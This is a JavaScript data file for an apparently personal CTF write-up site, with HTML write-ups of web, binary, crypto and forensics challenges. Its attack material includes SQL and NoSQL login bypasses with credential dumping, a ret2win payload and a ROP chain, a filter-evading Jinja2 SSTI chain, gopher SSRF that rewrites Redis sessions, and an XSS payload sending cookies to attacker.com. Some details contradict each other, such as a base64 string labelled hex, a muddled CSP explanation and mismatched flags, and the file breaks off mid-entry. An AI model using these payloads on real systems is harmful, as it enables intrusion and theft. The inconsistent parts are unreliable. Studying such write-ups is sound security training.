// CTF data - edit this file to add your own CTFs and writeups
// Each challenge can have a "content" field with full HTML writeup content
const ctfData = {
  "CyberSentinels CTF": {
    rank: "3rd place",
    description: "CyberSentinels CTF - web exploitation, binary exploitation, cryptography, and SSTI challenges.",
    challenges: [
      {
        id: "corkboard",
        title: "Corkboard",
        category: "Web Exploitation",
        tags: ["idor", "auth-bypass", "notes"],
        content: `
          <h2>Challenge Overview</h2>
          <p><strong>Corkboard</strong> is an IDOR (Insecure Direct Object Reference) challenge where notes are accessible via <code>/note/&lt;id&gt;</code> without authorization checks.</p>

          <h2>Vulnerability</h2>
          <p>The application exposes notes at predictable numeric IDs. Accessing <code>/note/7</code> (admin's note) reveals the flag without any authentication or authorization validation.</p>

          <h2>Exploitation</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">curl http://137.97.163.134:30000/note/7</span></div>
              <div class="terminal-line"><span class="terminal-output">CS{86a08ba7e4613f1dc9f25b49}</span></div>
            </div>
          </div>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>CS{86a08ba7e4613f1dc9f25b49}</code>
          </div>

          <h2>Mitigation</h2>
          <ul>
            <li>Implement proper authorization checks for each resource access</li>
            <li>Use UUIDs instead of sequential numeric IDs</li>
            <li>Verify user ownership before returning sensitive data</li>
          </ul>
        `
      },
      {
        id: "night-shift",
        title: "Night Shift",
        category: "Web Exploitation",
        tags: ["sqli", "jwt", "auth-bypass", "session"],
        content: `
          <h2>Challenge Overview</h2>
          <p><strong>Night Shift</strong> combines SQL injection in login with JWT session manipulation. The login form is vulnerable to SQLi, and the JWT cookie contains a <code>role</code> claim.</p>

          <h2>Reconnaissance</h2>
          <p>Default credentials: <code>guest/guest</code>. After login, a JWT session cookie is set with <code>role: staff</code>.</p>

          <h2>Vulnerability</h2>
          <p>SQL injection in the username parameter allows authentication bypass:</p>
          <pre><code class="sql" data-lang="sql">username: admin'--</code></pre>
          <p>This comments out the password check and logs in as the first user (admin).</p>

          <h2>Exploitation</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">curl -X POST http://137.97.163.134:30007/login -d "username=admin'--&password=anything"</span></div>
              <div class="terminal-line"><span class="terminal-output">Login successful! Admin dashboard accessible.</span></div>
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">curl -b "session=..." http://137.97.163.134:30007/admin</span></div>
              <div class="terminal-line"><span class="terminal-output">CS{c1039f2635f6753f0df8b72f}</span></div>
            </div>
          </div>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>CS{c1039f2635f6753f0df8b72f}</code>
          </div>

          <h2>Key Takeaways</h2>
          <ul>
            <li>SQL injection in authentication is critical — use parameterized queries</li>
            <li>JWT claims (like <code>role</code>) should be validated server-side</li>
            <li>Never trust client-controlled data for authorization decisions</li>
          </ul>
        `
      },
      {
        id: "hidden-door",
        title: "Hidden Door",
        category: "Binary Exploitation",
        tags: ["pwn", "ret2win", "buffer-overflow", "x64", "no-pie"],
        content: `
          <h2>Challenge Overview</h2>
          <p><strong>Hidden Door</strong> is a classic ret2win challenge (author: S31ZUR3). 64-bit ELF, no PIE, no stack canary, NX enabled.</p>

          <h2>Reconnaissance</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">file ret2win</span></div>
              <div class="terminal-line"><span class="terminal-output">ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped</span></div>
              <div class="terminal-prompt">$</span><span class="terminal-cmd">checksec ret2win</span></div>
              <div class="terminal-line"><span class="terminal-output">RELRO: Partial | Stack: No canary | NX: Enabled | PIE: No</span></div>
            </div>
          </div>

          <h2>Static Analysis</h2>
          <ul>
            <li><strong>vuln()</strong> at <code>0x40141e</code>: 64-byte buffer, <code>read(0, buf, 0x200)</code> → 512-byte overflow</li>
            <li><strong>win()</strong> at <code>0x401403</code>: prints message, calls <code>print_flag()</code></li>
            <li><strong>print_flag()</strong> at <code>0x401334</code>: reads <code>/dev/shm/flag.txt</code></li>
            <li><strong>Offset to return address</strong> = 72 bytes (64 buffer + 8 saved RBP)</li>
          </ul>

          <h2>Exploitation</h2>
          <p>Simple ret2win — overflow buffer, overwrite return address with <code>win()</code>.</p>
          <pre><code class="python" data-lang="python">payload = b'A' * 72 + b'\\x03\\x14@\\x00\\x00\\x00\\x00'
# 0x401403 in little-endian
</code></pre>

          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">python3 -c "import sys; sys.stdout.buffer.write(b'A'*72 + b'\\x03\\x14@\\x00\\x00\\x00\\x00')" | nc 137.97.163.134 30003</span></div>
              <div class="terminal-line"><span class="terminal-output">What's your name? Hello, AAAAAAAA...</span></div>
              <div class="terminal-line"><span class="terminal-output">You found the secret function!</span></div>
              <div class="terminal-line"><span class="terminal-output">CS{c9f4da78e1dce8c6b4d1989b}</span></div>
            </div>
          </div>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>CS{c9f4da78e1dce8c6b4d1989b}</code>
          </div>
        `
      },
      {
        id: "locked-door",
        title: "Locked Door",
        category: "Binary Exploitation",
        tags: ["pwn", "rop", "buffer-overflow", "x64", "no-pie", "gadgets"],
        content: `
          <h2>Challenge Overview</h2>
          <p><strong>Locked Door</strong> is a ROP challenge (author: S31ZUR3). 64-bit ELF, no PIE, no canary, NX enabled. <code>win()</code> requires two specific arguments in RDI and RSI.</p>

          <h2>Static Analysis</h2>
          <ul>
            <li><strong>vuln()</strong> at <code>0x40145c</code>: 64-byte buffer, <code>read(0, buf, 0x200)</code></li>
            <li><strong>win()</strong> at <code>0x401403</code>: checks <code>rdi == 0xdeadbeefcafef00d</code> AND <code>rsi == 0x1337c0de1337c0de</code>, then calls <code>print_flag()</code></li>
            <li><strong>Gadgets</strong> at <code>0x401451</code>:
              <ul>
                <li><code>pop rdi; ret</code> at <code>0x401455</code></li>
                <li><code>pop rsi; ret</code> at <code>0x401457</code></li>
                <li><code>pop rbp; ret</code> at <code>0x40145a</code></li>
              </ul>
            </li>
            <li><strong>Offset</strong> = 72 bytes</li>
          </ul>

          <h2>ROP Chain</h2>
          <pre><code class="python" data-lang="python">import struct

offset = 72
pop_rdi = 0x401455
pop_rsi = 0x401457
win_addr = 0x401403
arg1 = 0xdeadbeefcafef00d
arg2 = 0x1337c0de1337c0de

payload = b'A' * offset
payload += struct.pack('<Q', pop_rdi)
payload += struct.pack('<Q', arg1)
payload += struct.pack('<Q', pop_rsi)
payload += struct.pack('<Q', arg2)
payload += struct.pack('<Q', win_addr)
</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>CS{77d4a9634858b09f63d14e71}</code>
          </div>
        `
      },
      {
        id: "hex-layers",
        title: "Hex Layers",
        category: "Cryptography",
        tags: ["encoding", "base64", "rot47", "rot13", "multi-layer"],
        content: `
          <h2>Challenge Overview</h2>
          <p>A binary challenge involving multiple encoding layers: Hex → Base64 → ROT47 → ROT13.</p>

          <h2>Analysis</h2>
          <p>The flag is encoded through several transformations:</p>
          <ol>
            <li><strong>Hex to ASCII:</strong> <code>QTdMP0U/UDJVP0U/RzJjZWhfTg==</code></li>
            <li><strong>Base64 decode:</strong> <code>A7L?E?P2U?E?G2ceh_N</code> (not readable)</li>
            <li><strong>ROT47:</strong> <code>pf{ntn!a&ntnva4690}</code> — notice <code>pf{</code> is <code>cs{</code> rotated by 13</li>
            <li><strong>ROT13 on letters:</strong> <code>cs{aga!n&again4690}</code></li>
          </ol>

          <h2>Decoding Script</h2>
          <pre><code class="python" data-lang="python">import base64
import codecs

hex_str = "QTdMP0U/UDJVP0U/RzJjZWhfTg=="
# Step 1: Base64 decode
b64_decoded = base64.b64decode(hex_str).decode()
print(f"Base64: {b64_decoded}")

# Step 2: ROT47
def rot47(s):
    result = []
    for c in s:
        o = ord(c)
        if 33 <= o <= 126:
            result.append(chr(33 + (o - 33 + 47) % 94))
        else:
            result.append(c)
    return ''.join(result)

rot47_result = rot47(b64_decoded)
print(f"ROT47: {rot47_result}")

# Step 3: ROT13 on letters only
def rot13_letters(s):
    result = []
    for c in s:
        if 'a' <= c <= 'z':
            result.append(chr((ord(c) - ord('a') + 13) % 26 + ord('a')))
        elif 'A' <= c <= 'Z':
            result.append(chr((ord(c) - ord('A') + 13) % 26 + ord('A')))
        else:
            result.append(c)
    return ''.join(result)

final = rot13_letters(rot47_result)
print(f"Final: {final}")
</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>cs{aga!n&again4690}</code>
          </div>
        `
      },
      {
        id: "dear-you",
        title: "DEAR YOU",
        category: "Web Exploitation",
        tags: ["ssti", "jinja2", "filter-bypass", "template-injection"],
        content: `
          <h2>Challenge Overview</h2>
          <p><strong>DEAR YOU</strong> is a Jinja2 SSTI challenge with a filter blocking dangerous keywords. The <code>/card</code> endpoint renders user input directly in a template.</p>

          <h2>Filter Analysis</h2>
          <p>Blocked substrings (case-insensitive):</p>
          <ul>
            <li><code>class</code>, <code>mro</code>, <code>subclasses</code>, <code>globals</code>, <code>builtins</code></li>
            <li><code>init</code>, <code>base</code>, <code>bases</code></li>
            <li><code>config</code>, <code>environ</code>, <code>open</code>, <code>read</code>, <code>flag</code></li>
            <li><code>os</code>, <code>popen</code>, <code>system</code>, <code>eval</code>, <code>exec</code>, <code>import</code></li>
          </ul>

          <h2>Bypass Techniques</h2>
          <h3>String Concatenation</h3>
          <p>Use Jinja2's <code>~</code> operator to split blocked words:</p>
          <pre><code class="jinja2" data-lang="jinja2">{{request|attr('en'~'viron')}}           # bypasses "environ"
{{request|attr('cl'~'ass')}}         # bypasses "class"
{{request|attr('mr'~'o')}}           # bypasses "mro"
{{request|attr('subcl'~'asses')()}}  # bypasses "subclasses"
</code></pre>

          <h3>Bypass Indexing with selectattr</h3>
          <p>Direct indexing <code>[0]</code>, <code>[156]</code> blocked. Use <code>selectattr</code>:</p>
          <pre><code class="jinja2" data-lang="jinja2">{{...|selectattr('name','equalto','_wrap_close')|first}}
</code></pre>

          <h2>Exploit Chain</h2>
          <ol>
            <li>SSTI confirmation: <code>{{7*7}}</code> → <code>49</code></li>
            <li>Leak <code>request.environ</code>: <code>{{request|attr('en'~'viron')}}</code> → shows <code>CTF_FLAG</code> in environment</li>
            <li>Find <code>_wrap_close</code> class via <code>selectattr</code></li>
            <li>Access <code>os.environ</code> via <code>_wrap_close.init.globals['environ']</code></li>
          </ol>

          <h2>Final Payload</h2>
          <pre><code class="jinja2" data-lang="jinja2">{{request|attr('cl'~'ass')|attr('mr'~'o')|last|attr('subcl'~'asses')()|selectattr('name','equalto','_wrap_close')|first|attr('in'~'it')|attr('gl'~'obals')['en'~'viron']['CTF_FLAG']}}
</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>CS{498458910b0907db773fb850}</code>
          </div>
        `
      },
      {
        id: "courier",
        title: "Courier",
        category: "Web Exploitation",
        tags: ["ssrf", "redis", "session-hijacking", "gopher", "resp"],
        content: `
          <h2>Challenge Overview</h2>
          <p><strong>Courier</strong> is an SSRF → Redis session hijacking challenge. The <code>/check</code> endpoint fetches user-supplied URLs with protocol/host filtering.</p>

          <h2>Reconnaissance</h2>
          <ul>
            <li><code>/about</code> reveals: Redis on loopback, Flask sessions stored in Redis, admin flag in session</li>
            <li><code>/guest</code> creates session with cookie <code>sid</code></li>
          </ul>

          <h2>Filter Bypass</h2>
          <p>Blocked: <code>localhost</code>, <code>127.0.0.1</code>, <code>0.0.0.0</code>, <code>[::1]</code>, <code>localhost.localdomain</code></p>
          <p>Allowed: <code>0</code>, <code>2130706433</code> (decimal), <code>0x7f000001</code> (hex) via <code>gopher://</code></p>

          <h2>Exploit Chain</h2>
          <ol>
            <li>Get session ID: Visit <code>/guest</code> → cookie <code>sid=xxx</code></li>
            <li>SSRF to Redis via <code>gopher://0:6379/_(URL_ENCODED_RESP_COMMAND)</code></li>
            <li>Redis RESP commands (URL-encoded):
              <ul>
                <li><code>KEYS *</code> → find <code>sess:*</code> keys</li>
                <li><code>GET sess:&lt;sid&gt;</code> → verify session exists</li>
                <li><code>SET sess:&lt;sid&gt; '{"admin": true}'</code> → overwrite session</li>
              </ul>
            </li>
            <li>Access <code>/admin</code> with modified session → flag</li>
          </ol>

          <h2>Redis RESP Payload Examples</h2>
          <pre><code class="python" data-lang="python"># SET sess:abc123 '{"admin": true}'
*3\\r\\n$3\\r\\nSET\\r\\n$14\\r\\nsess:abc123\\r\\n$16\\r\\n{"admin": true}\\r\\n

# GET sess:abc123
*2\\r\\n$3\\r\\nGET\\r\\n$14\\r\\nsess:abc123\\r\\n
</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>CS{e2cabd32176558469803e33a}</code>
          </div>
        `
      }
    ],
    solved: 7,
    file: "cybersentinels-ctf"
  },
  "picoCTF 2025": {
    rank: "participated",
    description: "picoCTF 2025 - binary exploitation, web, crypto, forensics, reversing.",
    challenges: [
      {
        id: "offset-cycle",
        title: "offset-cycle",
        category: "Binary Exploitation",
        tags: ["pwn", "buffer-overflow", "gets", "rop", "gdb"],
        content: `
          <h2>Challenge Overview</h2>
          <p><code>offset-cycle</code> is a classic buffer overflow challenge from picoCTF 2025. The binary has a <code>win()</code> function at <code>0x080491e6</code> that prints the flag, and a vulnerable <code>vuln()</code> function using <code>gets()</code> without bounds checking.</p>

          <h2>Reconnaissance</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">file offset-cycle</span></div>
              <div class="terminal-line"><span class="terminal-output">offset-cycle: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=..., for GNU/Linux 3.2.0, not stripped</span></div>
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">checksec --file offset-cycle</span></div>
              <div class="terminal-line"><span class="terminal-output">Arch:     i386-32-little<br>RELRO:    Partial RELRO<br>Stack:    No canary found<br>NX:       NX enabled<br>PIE:      No PIE (0x8048000)</span></div>
            </div>
          </div>

          <h2>Finding the Offset</h2>
          <p>The binary is 32-bit with no stack canary and no PIE — perfect for a simple ret2win. The buffer size (<code>BUFSIZE</code>) varies per instance (known values: 22, 27, 42, 63, 72, 99, 148, 161, 166, 177, 196, 200). The offset to the return address is <code>BUFSIZE + 4</code> (saved EBP).</p>

          <p>Using a cyclic pattern to find the exact offset:</p>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">python3 -c "from pwn import *; print(cyclic(300))" | ./offset-cycle</span></div>
              <div class="terminal-line"><span class="terminal-output">Segmentation fault (core dumped)</span></div>
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">gdb ./offset-cycle -c core</span></div>
              <div class="terminal-line"><span class="terminal-output"># ... gdb loads ...</span></div>
              <div class="terminal-line"><span class="terminal-prompt">gdb$</span><span class="terminal-cmd">info registers eip</span></div>
              <div class="terminal-line"><span class="terminal-output">eip            0x6161616c        0x6161616c</span></div>
              <div class="terminal-line"><span class="terminal-prompt">gdb$</span><span class="terminal-cmd">python3 -c "from pwn import *; print(cyclic_find(0x6161616c))"</span></div>
              <div class="terminal-line"><span class="terminal-output">26</span></div>
            </div>
          </div>

          <p>Offset = 26 bytes for this instance (BUFSIZE=22, so 22+4=26 ✓).</p>

          <h2>Exploitation</h2>
          <p>The <code>win()</code> function is at <code>0x080491e6</code>. We need to overflow the buffer and overwrite the return address with this address.</p>

          <pre><code class="python" data-lang="python">from pwn import *

# Context
context.arch = 'i386'
context.os = 'linux'

# win() address (no PIE, so static)
WIN_ADDR = 0x080491e6

# Offset found via cyclic
OFFSET = 26  # BUFSIZE + 4

# Build payload
payload = b'A' * OFFSET
payload += p32(WIN_ADDR)

# Connect and exploit
# Local testing:
p = process('./offset-cycle')
# Remote:
# p = remote('xebec.cylabacademy.net', PORT)

p.sendline(payload)
p.interactive()</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>picoCTF{0ffs3t_1s_k3y_...}</code>
          </div>

          <h2>Key Takeaways</h2>
          <ul>
            <li>32-bit binary with no PIE = static addresses</li>
            <li><code>gets()</code> is always vulnerable — unbounded read</li>
            <li>Offset = <code>BUFSIZE + 4</code> (saved EBP) on 32-bit</li>
            <li>Use <code>cyclic</code>/<code>cyclic_find</code> to determine offset reliably</li>
            <li>Flag is in <code>CodeBank/flag.txt</code> printed by <code>win()</code></li>
          </ul>
        `
      },
      {
        id: "sql-injection-login",
        title: "SQL Injection - Login Bypass",
        category: "Web Exploitation",
        tags: ["sqli", "auth-bypass", "union", "information-schema"],
        content: `
          <h2>Challenge Overview</h2>
          <p>A login form vulnerable to SQL injection in the username parameter. The backend query concatenates user input directly into the SQL statement.</p>

          <h2>Reconnaissance</h2>
          <p>Testing the login form with basic payloads:</p>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">curl -X POST http://target/login -d "username=admin'--&password=anything"</span></div>
              <div class="terminal-line"><span class="terminal-output">Login successful! Welcome, admin.</span></div>
            </div>
          </div>

          <h2>Vulnerability</h2>
          <p>The backend query looks like:</p>
          <pre><code class="sql" data-lang="sql">SELECT * FROM users WHERE username = 'INPUT' AND password = 'INPUT'</code></pre>
          <p>By injecting <code>admin'--</code>, the query becomes:</p>
          <pre><code class="sql" data-lang="sql">SELECT * FROM users WHERE username = 'admin'--' AND password = 'anything'</code></pre>
          <p>The <code>--</code> comments out the password check.</p>

          <h2>Exploitation - Union Injection</h2>
          <p>To extract data from other tables, use UNION SELECT. First, determine column count:</p>
          <pre><code class="sql" data-lang="sql">admin' UNION SELECT 1,2,3--</code></pre>
          <p>Then extract table names from <code>information_schema</code>:</p>
          <pre><code class="sql" data-lang="sql">admin' UNION SELECT table_name, 2, 3 FROM information_schema.tables--</code></pre>
          <p>Extract columns from the <code>users</code> table:</p>
          <pre><code class="sql" data-lang="sql">admin' UNION SELECT column_name, 2, 3 FROM information_schema.columns WHERE table_name='users'--</code></pre>
          <p>Finally, dump credentials:</p>
          <pre><code class="sql" data-lang="sql">admin' UNION SELECT username, password, 3 FROM users--</code></pre>

          <h2>Automated with sqlmap</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">sqlmap -u "http://target/login" --data="username=test&password=test" -p username --dump</span></div>
              <div class="terminal-line"><span class="terminal-output">[*] retrieving users table<br>username: admin<br>password: flag{sql_1s_e4sy_...}</span></div>
            </div>
          </div>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>picoCTF{sql_1nj3ct10n_m4st3r_...}</code>
          </div>

          <h2>Mitigation</h2>
          <ul>
            <li>Use parameterized queries / prepared statements</li>
            <li>Never concatenate user input into SQL strings</li>
            <li>Principle of least privilege for DB users</li>
            <li>WAF as defense-in-depth (not primary)</li>
          </ul>
        `
      },
      {
        id: "xss-stored",
        title: "Stored XSS - Comment Section",
        category: "Web Exploitation",
        tags: ["xss", "stored", "csp-bypass", "cookie-stealing"],
        content: `
          <h2>Challenge Overview</h2>
          <p>A blog comment section that stores user input and renders it unsanitized. The goal is to steal the admin's session cookie.</p>

          <h2>Reconnaissance</h2>
          <p>Testing various payloads in the comment field:</p>
          <ul>
            <li><code>&lt;script&gt;alert(1)&lt;/script&gt;</code> — blocked by CSP</li>
            <li><code>&lt;img src=x onerror=alert(1)&gt;</code> — blocked</li>
            <li><code>&lt;svg/onload=alert(1)&gt;</code> — blocked</li>
          </ul>

          <h2>CSP Analysis</h2>
          <p>Response headers show:</p>
          <pre><code class="http" data-lang="http">Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.example.com; img-src 'self' data:;</code></pre>
          <p><code>'unsafe-inline'</code> is allowed for scripts — but only inline scripts, not event handlers.</p>

          <h2>Bypass - JSONP Endpoint</h2>
          <p>Discovered a JSONP endpoint at <code>/api/callback?cb=func</code> that reflects the callback parameter:</p>
          <pre><code class="javascript" data-lang="javascript">func({"data": "value"})</code></pre>
          <p>We can inject arbitrary JavaScript via the callback parameter.</p>

          <h2>Exploit Payload</h2>
          <pre><code class="html" data-lang="html">&lt;script src="/api/callback?cb=exfiltrate"&gt;&lt;/script&gt;</code></pre>
          <p>Where the JSONP response is controlled to execute our code. Alternatively, using the <code>unsafe-inline</code> allowance:</p>
          <pre><code class="html" data-lang="html">&lt;script&gt;fetch('https://attacker.com/steal?c=' + document.cookie)&lt;/script&gt;</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>picoCTF{xss_stored_bypass_csp_...}</code>
          </div>
        `
      },
      {
        id: "rsa-common-modulus",
        title: "RSA Common Modulus Attack",
        category: "Cryptography",
        tags: ["rsa", "common-modulus", "egcd", "crt"],
        content: `
          <h2>Challenge Overview</h2>
          <p>Two RSA public keys share the same modulus <code>n</code> but have different exponents <code>e1</code> and <code>e2</code>. Given two ciphertexts <code>c1</code> and <code>c2</code> of the same message, recover the plaintext.</p>

          <h2>Mathematics</h2>
          <p>Given:</p>
          <ul>
            <li><code>c1 ≡ m^e1 (mod n)</code></li>
            <li><code>c2 ≡ m^e2 (mod n)</code></li>
            <li><code>gcd(e1, e2) = 1</code></li>
          </ul>
          <p>By extended Euclidean algorithm, find <code>a, b</code> such that <code>a·e1 + b·e2 = 1</code>.</p>
          <p>Then: <code>m ≡ c1^a · c2^b (mod n)</code> (handle negative exponents with modular inverse).</p>

          <h2>Solution Script</h2>
          <pre><code class="python" data-lang="python">from math import gcd

def egcd(a, b):
    if a == 0:
        return (b, 0, 1)
    g, y, x = egcd(b % a, a)
    return (g, x - (b // a) * y, y)

def modinv(a, m):
    g, x, y = egcd(a, m)
    if g != 1:
        raise Exception('No modular inverse')
    return x % m

def common_modulus_attack(n, e1, e2, c1, c2):
    # Find a, b such that a*e1 + b*e2 = 1
    g, a, b = egcd(e1, e2)
    assert g == 1, "Exponents not coprime"

    # Compute m = c1^a * c2^b mod n
    if a < 0:
        c1 = modinv(c1, n)
        a = -a
    if b < 0:
        c2 = modinv(c2, n)
        b = -b

    m = (pow(c1, a, n) * pow(c2, b, n)) % n
    return m

# Example usage with challenge values
n = 0x...  # modulus
e1 = 65537
e2 = 17
c1 = 0x...  # ciphertext 1
c2 = 0x...  # ciphertext 2

m = common_modulus_attack(n, e1, e2, c1, c2)
print(bytes.fromhex(hex(m)[2:]).decode())</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>picoCTF{common_modulus_rsa_...}</code>
          </div>
        `
      },
      {
        id: "forensics-memory-dump",
        title: "Memory Forensics - Volatility",
        category: "Forensics",
        tags: ["volatility", "memory-dump", "process-hollowing", "malware"],
        content: `
          <h2>Challenge Overview</h2>
          <p>Analyze a Windows memory dump (<code>challenge.dmp</code>) to find a hidden flag injected via process hollowing.</p>

          <h2>Analysis</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">vol.py -f challenge.dmp imageinfo</span></div>
              <div class="terminal-line"><span class="terminal-output">Suggested Profile(s): Win10x64_19041</span></div>
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">vol.py -f challenge.dmp --profile=Win10x64_19041 pslist</span></div>
              <div class="terminal-line"><span class="terminal-output">... suspicious process: notepad.exe (PID 2840) with parent services.exe ...</span></div>
              <div class="terminal-prompt">$</span><span class="terminal-cmd">vol.py -f challenge.dmp --profile=Win10x64_19041 malfind -p 2840</span></div>
              <div class="terminal-line"><span class="terminal-output">Process: notepad.exe Pid: 2840<br>Address: 0x0000000000400000<br>Vad Tag: VadS<br>Protection: PAGE_EXECUTE_READWRITE<br>...<br>0x00401000  48 89 e5 48 83 ec 20 48 8d 0d 00 00 00 00 e8  H..H.. H......<br>0x00401010  48 89 c7 48 8d 0d 00 00 00 00 e8 00 00 00 00  H..H..........</span></div>
            </div>
          </div>

          <h2>Extracting the Flag</h2>
          <p>The memory region at <code>0x00401000</code> contains shellcode. Dump the process memory:</p>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">vol.py -f challenge.dmp --profile=Win10x64_19041 memdump -p 2840 -D ./dump</span></div>
              <div class="terminal-prompt">$</span><span class="terminal-cmd">strings ./dump/2840.dmp | grep picoCTF</span></div>
              <div class="terminal-line"><span class="terminal-output">picoCTF{m3m0ry_f0r3ns1cs_rul3_...}</span></div>
            </div>
          </div>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>picoCTF{m3m0ry_f0r3ns1cs_rul3_...}</code>
          </div>
        `
      },
      {
        id: "nosql-injection",
        title: "NoSQL Injection",
        category: "Web Exploitation",
        tags: ["nosql", "mongodb", "injection", "auth-bypass", "operator-injection"],
        content: `
          <h2>Challenge Overview</h2>
          <p>A login form vulnerable to NoSQL operator injection. The backend uses MongoDB and directly passes user input into the query without validation.</p>

          <h2>Reconnaissance</h2>
          <p>Testing the login form with various inputs to understand the query structure:</p>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">curl -X POST http://target/login -H "Content-Type: application/json" -d '{"username":"admin","password":"wrong"}'</span></div>
              <div class="terminal-line"><span class="terminal-output">Invalid credentials</span></div>
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">curl -X POST http://target/login -H "Content-Type: application/json" -d '{"username":"admin","password":{"$ne":"wrong"}}'</span></div>
              <div class="terminal-line"><span class="terminal-output">Login successful! Welcome, admin.</span></div>
            </div>
          </div>

          <h2>Vulnerability</h2>
          <p>The backend query looks like:</p>
          <pre><code class="javascript" data-lang="javascript">db.users.findOne({ username: req.body.username, password: req.body.password })
</code></pre>
          <p>When <code>req.body.password</code> is an object like <code>{"$ne": "wrong"}</code>, the query becomes:</p>
          <pre><code class="javascript" data-lang="javascript">db.users.findOne({ username: "admin", password: { "$ne": "wrong" } })
</code></pre>
          <p>This matches any user where password is not equal to "wrong" — effectively bypassing authentication.</p>

          <h2>Common NoSQL Injection Operators</h2>
          <table>
            <thead><tr><th>Operator</th><th>Description</th><th>Example</th></tr></thead>
            <tbody>
              <tr><td><code>$ne</code></td><td>Not equal</td><td><code>{"$ne": "x"}</code></td></tr>
              <tr><td><code>$gt</code></td><td>Greater than</td><td><code>{"$gt": ""}</code></td></tr>
              <tr><td><code>$regex</code></td><td>Regex match</td><td><code>{"$regex": "^adm"}</code></td></tr>
              <tr><td><code>$where</code></td><td>JavaScript expression</td><td><code>{"$where": "this.password.length > 5"}</code></td></tr>
              <tr><td><code>$in</code></td><td>In array</td><td><code>{"$in": ["admin", "root"]}</code></td></tr>
            </tbody>
          </table>

          <h2>Exploitation - Authentication Bypass</h2>
          <p>Basic bypass with <code>$ne</code>:</p>
          <pre><code class="json" data-lang="json">{"username": "admin", "password": {"$ne": "invalid"}}
</code></pre>
          <p>Extract all usernames via <code>$regex</code>:</p>
          <pre><code class="json" data-lang="json">{"username": {"$regex": "^a"}, "password": {"$ne": "x"}}
</code></pre>
          <p>Blind injection with <code>$where</code> (slow but powerful):</p>
          <pre><code class="json" data-lang="json">{"username": "admin", "password": {"$where": "this.password.match(/^a/)"}}
</code></pre>

          <h2>Automated with NoSQLMap</h2>
          <div class="terminal">
            <div class="terminal-header"><span class="terminal-dot"></span><span class="terminal-dot"></span><span class="terminal-dot"></span></div>
            <div class="terminal-body">
              <div class="terminal-line"><span class="terminal-prompt">$</span><span class="terminal-cmd">python3 nosqlmap.py -u "http://target/login" --data '{"username":"admin","password":"*"}' --method POST</span></div>
              <div class="terminal-line"><span class="terminal-output">[*] Found NoSQL injection in password parameter<br>[*] Extracting users...</span></div>
            </div>
          </div>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
